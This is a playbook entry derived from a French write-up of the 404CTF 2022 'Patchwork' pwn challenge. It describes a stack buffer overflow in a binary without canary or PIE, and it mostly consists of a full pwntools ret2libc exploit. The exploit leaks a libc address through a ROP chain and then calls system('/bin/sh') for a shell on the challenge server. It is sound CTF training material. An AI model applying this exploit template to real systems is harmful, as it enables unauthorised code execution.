# Patchwork

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D80902D64FDDF92E`
> Repository: apoirrier/CTFs-writeups
> Original path: 404CTF2022/Pwn/Patchwork.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/404CTF2022/Pwn/Patchwork.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 404 CTF 2022
**Difficulty:** 

## Description

Reversons le binaire avec Ghidra, la fonction main est la suivante : On remarque un buffer overflow sur local_48: on peut entrer 0x78 caractères mais le buffer n'en fait que 56. Contrairement au challenge SansProtection, cette fois ci des protections sont présentes: Heureusement pour nous, pas de canary ni PIE, donc on va pouvoir effectuer un ret2libc.

## Concept

Reproduce the documented solution for Patchwork and recover the flag.

## Objective

Reproduce the documented solution for Patchwork and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Solution

## Tools

netcat, python, pwntools, gdb, ghidra

## Phases

### exploitation: Solution

Le code suivant permet d'effectuer l'attaque: Flag :

```python
#!/usr/bin/env python3
from pwn import *

## Launching the program (remote, local or with GDB)
elf = ELF("./recrutement")
rop = ROP(elf)
libc = ELF("libc.so.6")

context.binary = elf
addr = "challenge.404ctf.fr"
port = 30690

def conn():
    if args.LOCAL:
        if args.GDB:
            r = process(["gdb", elf.path])
            r.recvuntil(b"gef\xe2\x9e\xa4")
            r.sendline(b"r")
        else:
            r = process([elf.path])
    else:
        r = remote(addr, port)

    return r

# OFFSET needed to overflow the buffer until the saved rip
OFFSET = b"a" * (56 + 8 + 8)

# address of MAIN
MAIN = elf.symbols['main']

def get_addr(sh, func_name):
    PUTS_PLT = elf.plt['puts']
    POP_RDI = (rop.find_gadget(['pop rdi', 'ret']))[0]
    RET = (rop.find_gadget(['ret']))[0]
    FUNC_GOT = elf.got[func_name]
    print(func_name + " GOT @ " + hex(FUNC_GOT))
    
    payload = OFFSET + p64(POP_RDI) + p64(FUNC_GOT) + p64(PUTS_PLT) + p64(RET) + p64(MAIN) 
    sh.sendline(payload)
    sh.recvline()

    recv = sh.recvline().strip()
    leak = u64(recv.ljust(8, "\x00".encode()))
    print("Leaked libc address,  "+func_name+": "+ hex(leak))
    libc.address = leak - libc.symbols[func_name]
    
    return leak

def launch_shell(sh):
    SYSTEM = libc.symbols["system"]
    BINSH = next(libc.search(b"/bin/sh"))
    POP_RDI = (rop.find_gadget(['pop rdi', 'ret']))[0]
    
    payload = OFFSET + p64(POP_RDI) + p64(BINSH) + p64(SYSTEM)
    sh.sendline(payload)

def main():
    r = conn()
    r.recvuntil(b"profession :\n")
    r.sendline(b"scientifique")
    r.recvuntil(b"candidature :\n")
    
    get_addr(r, "puts")
    r.recvuntil(b"profession :\n")
    r.sendline(b"scientifique")
    r.recvuntil(b"candidature :\n")
    

    launch_shell(r)

    r.interactive()

if __name__ == "__main__":
    main()
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `404CTF2022/Pwn/Patchwork.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/404CTF2022/Pwn/Patchwork.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
